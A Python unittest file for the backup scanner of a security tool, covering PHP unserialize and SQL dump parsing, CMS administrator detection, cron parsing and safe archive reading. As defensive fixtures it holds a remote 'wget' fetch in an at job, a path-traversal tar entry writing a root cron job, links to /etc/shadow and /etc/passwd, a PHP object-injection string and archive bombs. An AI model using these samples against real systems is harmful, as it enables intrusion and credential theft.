# Copyright (c) 2026 Fran Rudes (@Erothan-11)
# SPDX-License-Identifier: GPL-3.0-or-later
"""backup: the PHP serialize reader, the SQL dump reader, administrators of
seven platforms, scheduled tasks, and reading archives without extracting
them (unsafe names, links, bombs, limits)."""

import gzip
import io
import lzma
import os
import shutil
import tarfile
import tempfile
import unittest
import zipfile

import helpers  # noqa: F401  (puts the repository on sys.path)
import backup_fixtures as fx

from agentwall.backup import admins, phpser, schedules, sqldump
from agentwall.backup.config import Config, GlobSet, Limits, Rules, glob_regex
from agentwall.backup.manifest import series
from agentwall.backup.reader import Scanner, link_escapes, safe_name

RULES = Rules()


def scanner(limits=None):
    return Scanner(RULES, limits or Config().limits, admins.make_want(RULES))


def read_sql(text):
    return sqldump.read_dump(io.StringIO(text), admins.make_want(RULES))


class PHPSerializeTest(unittest.TestCase):
    def test_scalars_and_arrays(self):
        v, info = phpser.loads('a:5:{i:0;N;i:1;b:1;i:2;i:-7;i:3;d:0.5;s:1:"k";s:6:"h\xc3\xa9llo";}'.encode("latin-1"))
        self.assertEqual(v, {0: None, 1: True, 2: -7, 3: 0.5, "k": "h\xe9llo"})
        self.assertFalse(info["lenient"])

    def test_objects_are_never_built(self):
        v, info = phpser.loads('a:1:{s:1:"x";O:8:"Evil\\Cls":1:{s:3:"cmd";s:2:"id";}}')
        self.assertIsInstance(v["x"], phpser.PHPObject)
        self.assertEqual(v["x"].class_name, "Evil\\Cls")
        self.assertEqual(dict(v["x"]), {"cmd": "id"})
        self.assertEqual(info["objects"], 1)
        self.assertTrue(phpser.has_object(v))
        v, _ = phpser.loads('C:11:"ArrayObject":21:{x:i:0;a:0:{};m:a:0:{}}')
        self.assertEqual(v.class_name, "ArrayObject")
        v, _ = phpser.loads('a:2:{i:0;E:7:"Foo:Bar";i:1;r:1;}')
        self.assertEqual(v[0].class_name, "Foo:Bar")
        self.assertIsNone(v[1])

    def test_byte_lengths_and_lenient_fallback(self):
        v, info = phpser.loads('s:4:"\xc3\xa9t\xc3\xa9";'.encode("latin-1"))
        self.assertEqual(v, "\xe9t\xe9")
        v, info = phpser.loads('a:1:{s:3:"url";s:10:"https://www.example.org";}')
        self.assertEqual(v["url"], "https://www.example.org")
        self.assertTrue(info["lenient"])

    def test_bounds_and_errors(self):
        deep = "a:1:{i:0;" * 50 + "N;" + "}" * 50
        with self.assertRaises(phpser.PHPSerializeError):
            phpser.loads(deep, max_depth=32)
        with self.assertRaises(phpser.PHPSerializeError):
            phpser.loads("a:3:{i:0;i:1;}")
        with self.assertRaises(phpser.PHPSerializeError):
            phpser.loads("x:1;")
        with self.assertRaises(phpser.PHPSerializeError):
            phpser.loads("a:100:{" + "i:1;i:1;" * 100 + "}", max_items=10)
        self.assertTrue(phpser.looks_serialized('a:0:{}'))
        self.assertFalse(phpser.looks_serialized('hello'))


class SQLDumpTest(unittest.TestCase):
    def test_mysql_values_and_escapes(self):
        rows = sqldump.parse_values("(1,'it''s','a\\\\b\\nc',NULL,-2.5e3,0x41,_binary 'x\\0y'),(2,'',b'01',"
                                    "CURRENT_TIMESTAMP);", sqldump.MYSQL)
        self.assertEqual(rows[0], ["1", "it's", "a\\b\nc", None, "-2.5e3", "0x41", "x\0y"])
        self.assertEqual(rows[1], ["2", "", "b'01'", "CURRENT_TIMESTAMP"])

    def test_pg_values(self):
        rows = sqldump.parse_values("(1, 'it''s', E'tab\\there', '2026-01-01'::date, NULL);", sqldump.PG)
        self.assertEqual(rows[0], ["1", "it's", "tab\there", "2026-01-01", None])
        self.assertEqual(sqldump.unescape_copy("a\\tb\\\\c\\101"), "a\tb\\cA")
        self.assertIsNone(sqldump.unescape_copy("\\N"))

    def test_statement_end_ignores_quoted_semicolons(self):
        st, end = sqldump.scan_state("(1,'a;b\\';c'),(2,'x", None, sqldump.MYSQL)
        self.assertEqual((st, end), ("m", None))
        st, end = sqldump.scan_state("y;z');", st, sqldump.MYSQL)
        self.assertEqual(st, None)
        self.assertEqual(end, 5)

    def test_wordpress_mysql_dump(self):
        d = read_sql(fx.wp_dump(compromised=True))
        self.assertEqual(d.dialect, "mysql")
        self.assertEqual(d.dumped, "2026-12-21 03:00:01")
        self.assertEqual(d.columns["wp_users"][:5], ["id", "user_login", "user_pass", "user_nicename", "user_email"])
        self.assertEqual(d.problems, [])
        users = d.rows["wp-users"]
        self.assertEqual([r[2]["user_login"] for r in users], ["siteowner", "editor1", "wp_support"])
        for _t, _p, r in users:      # the password column is never kept
            self.assertNotIn("user_pass", r)
        self.assertEqual(len(d.rows["wp-options"]), 1)       # only 'cron'
        self.assertIn("wp_posts", d.tables)

    def test_text_that_looks_like_sql_is_not_a_row(self):
        d = read_sql(fx.wp_dump())
        self.assertNotIn("ghost", [r[2]["user_login"] for r in d.rows["wp-users"]])
        d = read_sql(fx.wp_dump(pg=True))
        self.assertNotIn("ghost", [r[2]["user_login"] for r in d.rows["wp-users"]])

    def test_postgres_dump(self):
        d = read_sql(fx.wp_dump(compromised=True, pg=True))
        self.assertEqual(d.dialect, "pg")
        self.assertEqual(d.tables["wp_users"].rows, 3)
        self.assertEqual([r[2]["user_email"] for r in d.rows["wp-users"]][2], "support-desk@example.net")
        self.assertEqual(len(d.rows["wp-usermeta"]), 3)      # capabilities rows only
        a = admins.find(d, Config(), [], "pg")
        self.assertEqual(sorted(x.login for x in a), ["siteowner", "wp_support"])
        self.assertEqual(len(admins.wp_cron(d, [], "pg")), 5)

    def test_custom_prefix_and_dump_without_create_table(self):
        text = "\n".join(l for l in fx.wp_dump(prefix="shop7_").splitlines()
                         if not l.startswith(("CREATE", "  ", ")")))
        d = read_sql(text)
        a = admins.find(d, Config(), [], "db")
        self.assertEqual([(x.site, x.login) for x in a], [("db/shop7_", "siteowner")])

    def test_oversized_statement_is_reported(self):
        text = "INSERT INTO `wp_users` VALUES (1,'%s');\n" % ("x" * 5000)
        d = sqldump.read_dump(io.StringIO(text), admins.make_want(RULES), max_statement=1000)
        self.assertTrue(any("longer" in p for p in d.problems))


class AdminsTest(unittest.TestCase):
    def admins(self, text, cfg=None):
        probs = []
        return admins.find(read_sql(text), cfg or Config(), probs, "db"), probs

    def test_wordpress_multisite(self):
        caps = fx.ser({"administrator": True})
        text = "\n".join([
            "CREATE TABLE `wp_users` (`ID` bigint, `user_login` varchar(60), `user_pass` varchar(255), "
            "`user_email` varchar(100), `user_registered` datetime);",
            "INSERT INTO `wp_users` VALUES (1,'net-admin','x','net@example.org','2025-01-01 00:00:00'),"
            "(2,'blog2-admin','x','b2@example.org','2025-01-01 00:00:00');",
            "CREATE TABLE `wp_usermeta` (`umeta_id` bigint, `user_id` bigint, `meta_key` varchar(255), "
            "`meta_value` longtext);",
            "INSERT INTO `wp_usermeta` VALUES (1,2,'wp_2_capabilities','%s'),(2,1,'wp_capabilities_backup','%s');"
            % (fx._esc(caps), fx._esc(caps)),
            "CREATE TABLE `wp_sitemeta` (`meta_id` bigint, `site_id` bigint, `meta_key` varchar(255), "
            "`meta_value` longtext);",
            "INSERT INTO `wp_sitemeta` VALUES (1,1,'site_admins','%s');" % fx._esc(fx.ser(["net-admin"]))])
        a, probs = self.admins(text)
        roles = sorted((x.login, x.role) for x in a)
        self.assertEqual(roles, [("blog2-admin", "administrator (blog 2)"), ("net-admin", "super-admin")])

    def test_drupal_8_and_7(self):
        d8 = "\n".join([
            "CREATE TABLE `users_field_data` (`uid` int, `langcode` varchar(12), `name` varchar(60), "
            "`pass` varchar(255), `mail` varchar(254), `created` int, `status` tinyint);",
            "INSERT INTO `users_field_data` VALUES (0,'en','','',NULL,0,0),(1,'en','root-user','x',"
            "'root@example.org',1700000000,1),(5,'en','helper','x','helper@example.org',1797600000,1),"
            "(6,'en','reader','x','reader@example.org',1797600000,1);",
            "CREATE TABLE `user__roles` (`bundle` varchar(128), `deleted` tinyint, `entity_id` int, "
            "`revision_id` int, `langcode` varchar(32), `delta` int, `roles_target_id` varchar(255));",
            "INSERT INTO `user__roles` VALUES ('user',0,5,5,'en',0,'administrator'),('user',0,6,6,'en',0,'editor');"])
        a, _ = self.admins(d8)
        self.assertEqual(sorted((x.login, x.role) for x in a),
                         [("helper", "administrator"), ("root-user", "uid 1 (superuser)")])
        d7 = "\n".join([
            "CREATE TABLE `users` (`uid` int, `name` varchar(60), `pass` varchar(128), `mail` varchar(254), "
            "`created` int, `status` tinyint);",
            "INSERT INTO `users` VALUES (1,'admin7','x','a7@example.org',1600000000,1),"
            "(3,'boss','x','boss@example.org',1600000000,1);",
            "CREATE TABLE `role` (`rid` int, `name` varchar(64), `weight` int);",
            "INSERT INTO `role` VALUES (3,'administrator',2);",
            "CREATE TABLE `users_roles` (`uid` int, `rid` int);", "INSERT INTO `users_roles` VALUES (3,3);"])
        a, _ = self.admins(d7)
        self.assertEqual(sorted(x.login for x in a), ["admin7", "boss"])

    def test_joomla_magento_prestashop(self):
        text = "\n".join([
            "CREATE TABLE `jos_users` (`id` int, `name` varchar(400), `username` varchar(150), `email` varchar(100),"
            " `password` varchar(100), `block` tinyint, `registerDate` datetime);",
            "INSERT INTO `jos_users` VALUES (42,'Site Owner','jowner','jo@example.com','x',0,'2020-01-01 00:00:00'),"
            "(43,'Writer','jwriter','jw@example.com','x',0,'2020-01-01 00:00:00');",
            "CREATE TABLE `jos_user_usergroup_map` (`user_id` int, `group_id` int);",
            "INSERT INTO `jos_user_usergroup_map` VALUES (42,8),(43,3);",
            "CREATE TABLE `admin_user` (`user_id` int, `firstname` varchar(32), `email` varchar(128), "
            "`username` varchar(40), `password` varchar(255), `created` timestamp, `is_active` smallint);",
            "INSERT INTO `admin_user` VALUES (1,'Ops','ops@example.com','mageadmin','x','2021-05-05 10:00:00',1);",
            "CREATE TABLE `ps_employee` (`id_employee` int, `id_profile` int, `lastname` varchar(255), "
            "`email` varchar(255), `passwd` varchar(255), `active` tinyint);",
            "INSERT INTO `ps_employee` VALUES (1,1,'Owner','shop@example.com','x',1),(2,4,'Clerk','clerk@example.com',"
            "'x',0);"])
        a, _ = self.admins(text)
        got = sorted((x.platform, x.login, x.role, x.active) for x in a)
        self.assertEqual(got, [("joomla", "jowner", "group 8", True), ("magento", "mageadmin", "admin_user", True),
                               ("prestashop", "clerk@example.com", "employee (profile 4)", False),
                               ("prestashop", "shop@example.com", "SuperAdmin", True)])

    def test_nextcloud(self):
        text = "\n".join([
            "CREATE TABLE `oc_users` (`uid` varchar(64), `displayname` varchar(64), `password` varchar(255), "
            "`uid_lower` varchar(64));",
            "INSERT INTO `oc_users` VALUES ('cloudadmin','Cloud Admin','x','cloudadmin'),('alex','Alex','x','alex');",
            "CREATE TABLE `oc_group_user` (`gid` varchar(64), `uid` varchar(64));",
            "INSERT INTO `oc_group_user` VALUES ('admin','cloudadmin'),('staff','alex');",
            "CREATE TABLE `oc_preferences` (`userid` varchar(64), `appid` varchar(32), `configkey` varchar(64), "
            "`configvalue` longtext);",
            "INSERT INTO `oc_preferences` VALUES ('cloudadmin','settings','email','cloud@example.net'),"
            "('cloudadmin','core','lang','en');"])
        a, _ = self.admins(text)
        self.assertEqual([(x.platform, x.login, x.email) for x in a], [("nextcloud", "cloudadmin", "cloud@example.net")])

    def test_wp_cron(self):
        d = read_sql(fx.wp_dump(compromised=True))
        evs = admins.wp_cron(d, [], "db")
        hooks = sorted(e.hook for e in evs)
        self.assertIn("wp_maintenance_check", hooks)
        bad = [e for e in evs if e.hook == "wp_maintenance_check"][0]
        self.assertEqual(bad.schedule, "single")
        self.assertIn("203.0.113.50", bad.args_text)


class SchedulesTest(unittest.TestCase):
    def test_crontabs_and_redaction(self):
        t = schedules.parse("etc/crontab", fx.CRONTAB)
        self.assertEqual([x.user for x in t], ["root", "root"])
        self.assertIn("--password=***", t[1].command)
        self.assertNotIn("fake-not-a-secret", t[1].command)
        t = schedules.parse("var/spool/cron/crontabs/www-data", fx.EVIL_CRON)
        self.assertEqual((t[0].user, t[0].when), ("www-data", "*/5 * * * *"))
        t = schedules.parse("etc/cron.d/x", b"MAILTO=ops@example.com\n@reboot root /opt/x -pS3cret\n")
        self.assertEqual(t[0].when, "@reboot")
        self.assertIn("-p***", t[0].command)

    def test_timers_services_at_anacron(self):
        t = schedules.parse("etc/systemd/system/sync.timer", b"[Timer]\nOnCalendar=*-*-* 03:00\nUnit=sync.service\n")
        self.assertEqual((t[0].kind, t[0].when, t[0].command), ("systemd-timer", "OnCalendar=*-*-* 03:00",
                                                                "unit sync.service"))
        t = schedules.parse("etc/systemd/system/sync.service", b"[Service]\nUser=www-data\nExecStart=/opt/sync\n")
        self.assertEqual((t[0].user, t[0].command), ("www-data", "/opt/sync"))
        at = b"#!/bin/sh\n# atrun uid=33 gid=33\nexport PATH\ncd /var/www || {\n echo 'x'\n}\nwget -q http://203.0.113.9/a\n"
        t = schedules.parse("var/spool/cron/atjobs/a0001", at)
        self.assertEqual((t[0].kind, t[0].user), ("at", "uid 33"))
        t = schedules.parse("etc/anacrontab", b"1\t5\tcron.daily\trun-parts /etc/cron.daily\n")
        self.assertEqual(t[0].kind, "anacron")
        self.assertEqual(schedules.parse("var/www/index.php", b"x"), [])


class GlobTest(unittest.TestCase):
    def test_globs(self):
        g = GlobSet(["wp-content/uploads/**", "etc/crontab", "/srv/only-here"])
        self.assertTrue(g.match("var/www/site/wp-content/uploads/2026/x.php"))
        self.assertTrue(g.match("wp-content/uploads/x.php"))
        self.assertTrue(g.match("etc/crontab"))
        self.assertFalse(g.match("etc/crontab.bak"))
        self.assertTrue(g.match("srv/only-here"))
        self.assertFalse(g.match("x/srv/only-here"))
        self.assertEqual(glob_regex("a/*.php"), r"(?:^|.*/)a/[^/]*\.php$")

    def test_series(self):
        self.assertEqual(series("site-2026-12-21.tar.gz"), "site.tar.gz")
        self.assertEqual(series("db_20261221T0300.sql.gz"), "db.sql.gz")
        self.assertEqual(series("backup-1797724800.zip"), "backup.zip")
        self.assertEqual(series("plain.tar"), "plain.tar")

    def test_rules_file_loads(self):
        names = {r.name for r in RULES.rules}
        for n in ("script-in-uploads", "core-modified", "server-config", "mu-plugin-added", "scheduled-task-file",
                  "ssh-keys", "wp-drop-in"):
            self.assertIn(n, names)
        self.assertTrue(RULES.hook_known("wp_version_check"))
        self.assertTrue(RULES.hook_known("woocommerce_something_new"))
        self.assertFalse(RULES.hook_known("shop_helper_sync"))
        with self.assertRaises(ValueError):
            Rules(text="[rule:x]\nseverity = loud\n")
        with self.assertRaises(ValueError):
            Rules(text="[nope]\n")
        with self.assertRaises(ValueError):
            Config(text="[backup]\nunknown = 1\n")


class ReaderTest(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.mkdtemp(prefix="aw-backup-")

    def tearDown(self):
        shutil.rmtree(self.tmp, ignore_errors=True)

    def files(self):
        f = fx.site_files()
        return {p: v for p, v in f.items()}

    def test_same_hashes_in_every_format(self):
        files = self.files()
        top = os.path.join(self.tmp, "tree")
        fx.write_tree(top, files)
        results = {"dir": scanner().scan(top, "x")}
        for comp, ext in (("gz", ".tar.gz"), ("xz", ".tar.xz"), ("bz2", ".tar.bz2"), ("", ".tar")):
            path = os.path.join(self.tmp, "site-2026-12-20" + ext)
            with open(path, "wb") as fh:
                fh.write(fx.tar_bytes(files, prefix="site-2026-12-20/", compression=comp))
            results[ext] = scanner().scan(path, "x")
        zpath = os.path.join(self.tmp, "site.zip")
        with zipfile.ZipFile(zpath, "w", zipfile.ZIP_DEFLATED) as z:
            for p, (data, _m) in sorted(files.items()):
                z.writestr(p, data)
        results["zip"] = scanner().scan(zpath, "x")
        want = {p: __import__("hashlib").sha256(d).hexdigest() for p, (d, _m) in files.items()}
        for k, sc in results.items():
            got = {p: e.sha256 for p, e in sc.entries.items() if e.type == "file"}
            self.assertEqual(got, want, k)
            self.assertTrue(sc.complete, k)
            self.assertEqual(sc.problems, [], k)
        self.assertEqual(results[".tar.gz"].strip, "site-2026-12-20")
        self.assertEqual(results["dir"].strip, "")
        self.assertIn("etc/crontab", results[".tar.xz"].kept)

    def test_unsafe_names_and_links_are_reported_not_followed(self):
        def node(name, typ, link="", data=None):
            def make():
                ti = tarfile.TarInfo(name)
                ti.type = typ
                ti.linkname = link
                if data is not None:
                    ti.size = len(data)
                return ti, data
            return make
        extra = [node("../../etc/cron.d/evil", tarfile.REGTYPE, data=b"* * * * * root id\n"),
                 node("/abs/path.txt", tarfile.REGTYPE, data=b"abs"),
                 node("var/www/site/wp-content/uploads/link", tarfile.SYMTYPE, "/etc/shadow"),
                 node("var/www/site/hard", tarfile.LNKTYPE, "../../../etc/passwd"),
                 node("etc/crontab", tarfile.REGTYPE, data=b"# second copy\n")]
        data = fx.tar_bytes(fx.site_files(), extra=extra)
        sc = scanner().scan("mem.tar.gz", "x", fileobj=io.BytesIO(data))
        kinds = sorted({(p.kind, p.path) for p in sc.problems})
        self.assertIn(("unsafe-path", "../../etc/cron.d/evil"), kinds)
        self.assertIn(("unsafe-path", "abs/path.txt"), kinds)
        self.assertIn(("unsafe-path", "../../../etc/passwd"), kinds)
        self.assertIn(("duplicate-entry", "etc/crontab"), kinds)
        link = sc.entries["var/www/site/wp-content/uploads/link"]
        self.assertEqual((link.type, link.link, link.sha256), ("symlink", "/etc/shadow", None))
        self.assertTrue(link_escapes("a/b", "../../x"))
        self.assertFalse(link_escapes("a/b", "../c"))
        self.assertEqual(safe_name("./a\\b/../c")[1], ["'..' in the name"])
        self.assertFalse(os.path.exists(os.path.join(self.tmp, "etc")))

    @unittest.skipIf(os.name == "nt", "creating symbolic links needs extra rights on Windows")
    def test_directory_symlinks_are_not_walked(self):
        top = os.path.join(self.tmp, "tree")
        fx.write_tree(top, {"a/file.txt": (b"x", 0o644)})
        outside = os.path.join(self.tmp, "outside")
        fx.write_tree(outside, {"secret.txt": (b"y", 0o644)})
        os.symlink(outside, os.path.join(top, "a", "out"))
        sc = scanner().scan(top, "x")
        self.assertEqual(sc.entries["a/out"].type, "symlink")
        self.assertNotIn("a/out/secret.txt", sc.entries)

    def test_zip_bomb_is_not_decompressed(self):
        zpath = os.path.join(self.tmp, "b.zip")
        with zipfile.ZipFile(zpath, "w", zipfile.ZIP_DEFLATED) as z:
            z.writestr("big.sql", b"\0" * (8 * 1024 * 1024))
            z.writestr("ok.txt", b"fine")
        sc = scanner().scan(zpath, "x")
        self.assertEqual([p.kind for p in sc.problems], ["archive-bomb"])
        self.assertIsNone(sc.entries["big.sql"].sha256)
        self.assertIsNotNone(sc.entries["ok.txt"].sha256)

    def test_tar_bomb_stops_at_the_ratio(self):
        buf = io.BytesIO()
        with tarfile.open(fileobj=buf, mode="w:gz") as tf:
            ti = tarfile.TarInfo("zeros.bin")
            ti.size = 80 * 1024 * 1024
            tf.addfile(ti, io.BytesIO(b"\0" * ti.size))
        sc = scanner(Limits(max_ratio=50)).scan("z.tar.gz", "x", fileobj=io.BytesIO(buf.getvalue()))
        self.assertFalse(sc.complete)
        self.assertIn("archive-bomb", [p.kind for p in sc.problems])

    def test_gzip_sql_bomb_and_file_limit(self):
        data = gzip.compress(b"-- MySQL dump\n" + b"\0" * (80 * 1024 * 1024))
        sc = scanner(Limits(max_ratio=50)).scan("db.sql.gz", "x", fmt="sql", fileobj=io.BytesIO(data))
        self.assertIn("archive-bomb", [p.kind for p in sc.problems])
        top = os.path.join(self.tmp, "t")
        fx.write_tree(top, {"big.bin": (b"x" * 5000, 0o644), "small.bin": (b"y", 0o644)})
        sc = scanner(Limits(max_file_bytes=1000)).scan(top, "x")
        self.assertIsNone(sc.entries["big.bin"].sha256)
        self.assertEqual([p.kind for p in sc.problems], ["file-too-large"])
        sc = scanner(Limits(max_entries=1)).scan(top, "x")
        self.assertFalse(sc.complete)

    def test_sql_sources_plain_and_compressed(self):
        text = fx.wp_dump().encode("utf-8")
        for name, data in (("db-2026-12-20.sql", text), ("db-2026-12-20.sql.gz", gzip.compress(text)),
                           ("db-2026-12-20.sql.xz", lzma.compress(text))):
            path = os.path.join(self.tmp, name)
            with open(path, "wb") as fh:
                fh.write(data)
            sc = scanner().scan(path, "db")
            self.assertEqual(sc.kind, "sql")
            self.assertEqual(len(sc.dumps), 1, name)
            self.assertEqual(list(sc.entries), [series(name)])
            self.assertEqual(sc.size, len(data))
            self.assertEqual(sorted(sc.dumps[0][1].rows), ["wp-options", "wp-usermeta", "wp-users"])

    def test_dump_inside_a_tar(self):
        files = dict(fx.site_files())
        files["backup/db.sql.gz"] = (gzip.compress(fx.wp_dump().encode("utf-8")), 0o600)
        sc = scanner().scan("m.tar.gz", "x", fileobj=io.BytesIO(fx.tar_bytes(files)))
        self.assertEqual([p for p, _d in sc.dumps], ["backup/db.sql.gz"])

    def test_content_patterns_in_memory(self):
        files = fx.site_files(compromised=True)
        sc = scanner().scan("m.tar.gz", "x", fileobj=io.BytesIO(fx.tar_bytes(files)))
        hits = {p: {h[0] for h in v} for p, v in sc.hits.items()}
        self.assertIn("eval-decode", hits["var/www/site/wp-content/uploads/2026/12/cache.php"])
        self.assertIn("php-in-image", hits["var/www/site/wp-content/uploads/2026/12/logo.png"])
        self.assertIn("php-handler-images", hits["var/www/site/.htaccess"])
        self.assertIn("known-shell", hits["var/www/site/wp-content/plugins/scanner/signatures.php"])
        self.assertEqual(sc.magic["var/www/site/wp-content/uploads/2026/12/kworker"], "ELF")

    def test_unsupported_and_unknown_formats(self):
        p = os.path.join(self.tmp, "x.tar.zst")
        open(p, "wb").close()
        with self.assertRaises(ValueError):
            scanner().scan(p, "x")
        p = os.path.join(self.tmp, "x.bin")
        with open(p, "wb") as fh:
            fh.write(b"random bytes")
        with self.assertRaises(ValueError):
            scanner().scan(p, "x")
        p = os.path.join(self.tmp, "x.dump")
        with open(p, "wb") as fh:
            fh.write(b"PGDMP\x01\x0e")
        with self.assertRaises(ValueError):
            scanner().scan(p, "x")


if __name__ == "__main__":
    unittest.main()
